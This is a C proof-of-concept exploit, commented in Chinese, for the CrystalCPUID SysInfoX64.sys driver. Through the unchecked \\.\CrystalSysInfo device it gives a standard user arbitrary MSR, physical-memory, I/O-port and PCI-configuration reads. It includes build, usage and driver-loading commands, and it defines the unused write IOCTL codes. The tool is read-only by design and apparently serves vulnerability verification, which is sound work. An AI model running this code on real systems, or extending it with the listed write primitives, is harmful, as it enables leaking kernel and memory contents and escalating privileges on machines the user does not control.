/*
 * sysinfo_poc.c
 *
 * Crystal Dew World SysInfoX64.sys（CrystalCPUID 4.15.5.0 随包驱动）
 * 设备 \\.\CrystalSysInfo 的 IOCTL 对调用者没有任何身份校验，
 * 普通用户可借驱动读取任意 MSR、任意物理内存、任意 I/O 端口、
 * 任意 PCI 配置空间。
 *
 * 本 PoC 只做只读验证，不含任何写原语（WRMSR / 物理内存写 /
 * 物理内存拷贝与填充 / 端口写 / PCI 配置写）。写原语只应在
 * 隔离虚拟机中单独验证，极易蓝屏。
 *
 * 编译 (x64)：
 *   x86_64-w64-mingw32-gcc -O2 -municode -o sysinfo_poc.exe sysinfo_poc.c
 *
 * 用法（以标准用户或 runas /trustlevel:0x20000 启动）：
 *   sysinfo_poc.exe /probe                     打开设备并读版本/打开计数
 *   sysinfo_poc.exe /msr 0x10                  读任意 MSR（示例：TSC）
 *   sysinfo_poc.exe /lstar                     读 IA32_LSTAR (0xC0000082)
 *   sysinfo_poc.exe /phys 0xF0000 32           读物理地址 32 字节
 *   sysinfo_poc.exe /smbios                    在 0xF0000-0xFFFFF 扫 SMBIOS/RSDP
 *   sysinfo_poc.exe /port 0x80                 读 1 字节 I/O 端口
 *   sysinfo_poc.exe /port 0xCF8 4              读 4 字节 I/O 端口
 *   sysinfo_poc.exe /pci 0 0 0 0x00 4          PCI 配置读：bus dev fn offset len
 *
 * 前提：驱动已加载（运行 CrystalCPUID，或管理员执行
 *   sc create SysInfoX64 type= kernel start= demand binPath= C:\test\SysInfoX64.sys
 *   sc start SysInfoX64），否则 CreateFile 返回错误 2。
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdio.h>
#include <stdarg.h>
#include <wchar.h>
#include <stdint.h>
#include <stdlib.h>

#define IOCTL_RDMSR       0x9C402604
#define IOCTL_WRMSR       0x9C402608   /* 本 PoC 不使用 */
#define IOCTL_VERSION     0x9C402664
#define IOCTL_IN8         0x9C406400
#define IOCTL_IN16        0x9C406404
#define IOCTL_IN32        0x9C406408
#define IOCTL_PHYS_READ   0x9C406480
#define IOCTL_PCI_READ    0x9C406500
#define IOCTL_OUT8        0x9C40A440   /* 本 PoC 不使用 */
#define IOCTL_PHYS_WRITE  0x9C40A4C0   /* 本 PoC 不使用 */
#define IOCTL_PCI_WRITE   0x9C40A540   /* 本 PoC 不使用 */

static HANDLE g_dev = INVALID_HANDLE_VALUE;
static FILE  *g_log;

static void logw(const wchar_t *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfwprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static BOOL ioctl_buf(DWORD code, const void *in, DWORD inlen,
                      void *out, DWORD outlen, DWORD *ret)
{
    DWORD br = 0;
    BOOL ok = DeviceIoControl(g_dev, code, (LPVOID)in, inlen,
                              out, outlen, &br, NULL);
    if (ret) *ret = br;
    return ok;
}

static int cmd_probe(void)
{
    DWORD ver = 0xFFFFFFFF, ret = 0;
    if (!ioctl_buf(IOCTL_VERSION, &ver, 0, &ver, sizeof(ver), &ret)) {
        logw(L"[!] IOCTL 0x9C402664 失败 err=%lu\n", GetLastError());
        return 1;
    }
    logw(L"[+] 设备打开成功，版本/打开计数 = %lu（返回 %lu 字节）\n", ver, ret);
    return 0;
}

static int cmd_msr(DWORD index)
{
    DWORD in = index, ret = 0;
    uint64_t val = 0;
    if (!ioctl_buf(IOCTL_RDMSR, &in, sizeof(in), &val, sizeof(val), &ret)) {
        logw(L"[!] RDMSR(0x%08lX) 失败 err=%lu\n", index, GetLastError());
        return 1;
    }
    logw(L"[+] RDMSR(0x%08lX) = 0x%016llX（%lu 字节）\n",
         index, (unsigned long long)val, ret);
    return 0;
}

/* 物理内存读：{物理地址低32位, 宽度, 数量}，输出长度 >= 宽度*数量 */
static BOOL read_phys(DWORD pa, DWORD width, DWORD count, void *out, DWORD outlen)
{
    DWORD req[3];
    req[0] = pa; req[1] = width; req[2] = count;
    return ioctl_buf(IOCTL_PHYS_READ, req, sizeof(req), out, outlen, NULL);
}

static int cmd_phys(DWORD pa, DWORD len)
{
    BYTE buf[256];
    DWORD i;
    if (len > sizeof(buf)) len = sizeof(buf);
    if (!read_phys(pa, 1, len, buf, len)) {
        logw(L"[!] 物理读 0x%08lX 失败 err=%lu\n", pa, GetLastError());
        return 1;
    }
    logw(L"[+] PHYS[0x%08lX..0x%08lX] =\n    ", pa, pa + len);
    for (i = 0; i < len; i++) logw(L"%02X ", buf[i]);
    logw(L"\n    ascii: ");
    for (i = 0; i < len; i++)
        logw(L"%lc", (buf[i] >= 32 && buf[i] < 127) ? buf[i] : L'.');
    logw(L"\n");
    return 0;
}

static int cmd_smbios(void)
{
    BYTE buf[16];
    DWORD pa;
    for (pa = 0xF0000; pa < 0x100000; pa += 16) {
        if (!read_phys(pa, 1, 16, buf, 16)) continue;
        if (!memcmp(buf, "_SM_", 4) || !memcmp(buf, "_SM3", 4) ||
            !memcmp(buf, "_RSD", 4)) {
            logw(L"[+] %hs 签名 @ 物理 0x%08lX: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                 !memcmp(buf, "_SM_", 4) ? "_SM_" :
                 !memcmp(buf, "_SM3", 4) ? "_SM3" : "_RSD",
                 pa, buf[0], buf[1], buf[2], buf[3],
                 buf[4], buf[5], buf[6], buf[7]);
            return 0;
        }
    }
    logw(L"[-] 0xF0000-0xFFFFF 未找到 SMBIOS/RSDP 签名（固件可能不同）\n");
    return 1;
}

static int cmd_port(DWORD port, DWORD width)
{
    DWORD in = port, ret = 0;
    BYTE out[8] = {0};
    DWORD code;
    if (width != 1 && width != 2 && width != 4) {
        logw(L"[!] 宽度只能是 1/2/4\n");
        return 2;
    }
    code = (width == 1) ? IOCTL_IN8 : (width == 2) ? IOCTL_IN16 : IOCTL_IN32;
    if (!ioctl_buf(code, &in, sizeof(in), out, width, &ret)) {
        logw(L"[!] IN 端口 0x%lX 失败 err=%lu\n", port, GetLastError());
        return 1;
    }
    if (width == 1)      logw(L"[+] in al,  0x%04lX = 0x%02X\n",  port & 0xFFFF, out[0]);
    else if (width == 2) logw(L"[+] in ax,  0x%04lX = 0x%04X\n",  port & 0xFFFF, *(WORD *)out);
    else                 logw(L"[+] in eax, 0x%04lX = 0x%08lX\n", port & 0xFFFF, *(DWORD *)out);
    return 0;
}

/* PCI 配置读：in = {bus<<8 | dev<<3 | fn, offset}，长度取输出长度 */
static int cmd_pci(DWORD bus, DWORD dev, DWORD fn, DWORD off, DWORD len)
{
    DWORD req[2];
    BYTE out[32];
    DWORD ret = 0, i;
    if (len > sizeof(out)) len = sizeof(out);
    req[0] = ((bus & 0xFF) << 8) | ((dev & 7) << 3) | (fn & 7);
    req[1] = off;
    if (!ioctl_buf(IOCTL_PCI_READ, req, sizeof(req), out, len, &ret)) {
        logw(L"[!] PCI 读失败 err=%lu\n", GetLastError());
        return 1;
    }
    logw(L"[+] PCI[b=%lu d=%lu f=%lu off=0x%02lX] = ", bus, dev, fn, off);
    for (i = 0; i < len; i++) logw(L"%02X ", out[i]);
    logw(L"\n");
    return 0;
}

int wmain(int argc, wchar_t **argv)
{
    WCHAR logpath[MAX_PATH];
    WCHAR *slash;
    int rc = 2;

    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"sysinfo_poc.log");
    else wcscpy(logpath, L"sysinfo_poc.log");
    g_log = _wfopen(logpath, L"a, ccs=UTF-8");

    logw(L"\n=== Crystal SysInfoX64.sys \\\\.\\CrystalSysInfo PoC（只读） ===\n");

    g_dev = CreateFileW(L"\\\\.\\CrystalSysInfo",
                        GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        logw(L"[!] 打开 \\\\.\\CrystalSysInfo 失败 err=%lu（驱动未加载？）\n", GetLastError());
        return 1;
    }
    logw(L"[+] CreateFileW(\\\\.\\CrystalSysInfo) ok\n");

    if (argc < 2) {
        logw(L"用法:\n");
        logw(L"  %ls /probe\n", argv[0]);
        logw(L"  %ls /msr <hex-index>\n", argv[0]);
        logw(L"  %ls /lstar\n", argv[0]);
        logw(L"  %ls /phys <hex-addr> <len>\n", argv[0]);
        logw(L"  %ls /smbios\n", argv[0]);
        logw(L"  %ls /port <hex-port> [1|2|4]\n", argv[0]);
        logw(L"  %ls /pci <bus> <dev> <fn> <hex-offset> <len>\n", argv[0]);
        CloseHandle(g_dev);
        return 2;
    }

    if (!wcscmp(argv[1], L"/probe")) {
        rc = cmd_probe();
    } else if (!wcscmp(argv[1], L"/msr") && argc > 2) {
        rc = cmd_msr((DWORD)wcstoul(argv[2], NULL, 0));
    } else if (!wcscmp(argv[1], L"/lstar")) {
        rc = cmd_msr(0xC0000082);
    } else if (!wcscmp(argv[1], L"/phys") && argc > 3) {
        rc = cmd_phys((DWORD)wcstoul(argv[2], NULL, 0),
                      (DWORD)wcstoul(argv[3], NULL, 0));
    } else if (!wcscmp(argv[1], L"/smbios")) {
        rc = cmd_smbios();
    } else if (!wcscmp(argv[1], L"/port") && argc > 2) {
        DWORD w = (argc > 3) ? (DWORD)wcstoul(argv[3], NULL, 0) : 1;
        rc = cmd_port((DWORD)wcstoul(argv[2], NULL, 0), w);
    } else if (!wcscmp(argv[1], L"/pci") && argc > 6) {
        rc = cmd_pci((DWORD)wcstoul(argv[2], NULL, 0),
                     (DWORD)wcstoul(argv[3], NULL, 0),
                     (DWORD)wcstoul(argv[4], NULL, 0),
                     (DWORD)wcstoul(argv[5], NULL, 0),
                     (DWORD)wcstoul(argv[6], NULL, 0));
    } else {
        logw(L"[!] 参数错误，直接运行查看用法\n");
    }

    CloseHandle(g_dev);
    logw(L"done - read only, nothing was written\n");
    return rc;
}
